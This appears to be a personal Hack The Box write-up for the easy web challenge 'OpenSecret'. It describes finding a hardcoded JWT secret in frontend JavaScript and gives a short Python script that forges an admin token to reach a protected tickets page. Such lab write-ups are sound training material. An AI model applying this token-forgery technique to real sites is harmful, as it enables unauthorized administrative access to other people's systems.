---
type: challenge
platform: Hack The Box
category: "web"
difficulty: "easy"
status: Documents
date_started: 2026-01-26
date_completed: 2026-01-26
tags:
  - htb
  - challenge
---

# OpenSecret

## Overview

**Category:** web
**Difficulty:** easy
**Platform:** Hack The Box
**Date:** 2026-01-26

> [!note] Challenge Scenario
> OpenSecret is a web challenge where you need to gain access to a protected section of the website.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

While examining the frontend source code (JavaScript files), a hardcoded secret key for signing JWT tokens was discovered.

```javascript
// snippet from frontend JS
const JWT_SECRET = "super_secret_key_123";
```

The application uses JWT for user authentication. Having the secret key, we can create (forge) a token for any user, including the administrator.

## Exploitation

1.  **Finding the secret**: Open browser developer tools (F12), go to the "Sources" or "Network" tab and examine the loaded JS files. Find the variable containing the secret key.
2.  **Creating the token**: Use the found key to create a new JWT. In the payload, set `role: admin` or `username: admin` (depending on what the server expects).
3.  **Accessing the flag**: Replace the current token in Cookies or LocalStorage with the forged one and navigate to `/tickets`. There, in one of the internal notes, you'll find the flag.

### Example code for token generation (Python)

```python
import jwt

secret = "super_secret_key_123" # found key
payload = {
    "user": "admin",
    "role": "admin"
}

token = jwt.encode(payload, secret, algorithm="HS256")
print(token)
```

> [!info] Tools Used
>
> - `browser_devtools`
> - `jwt.io`

## Flag

`HTB{...}`
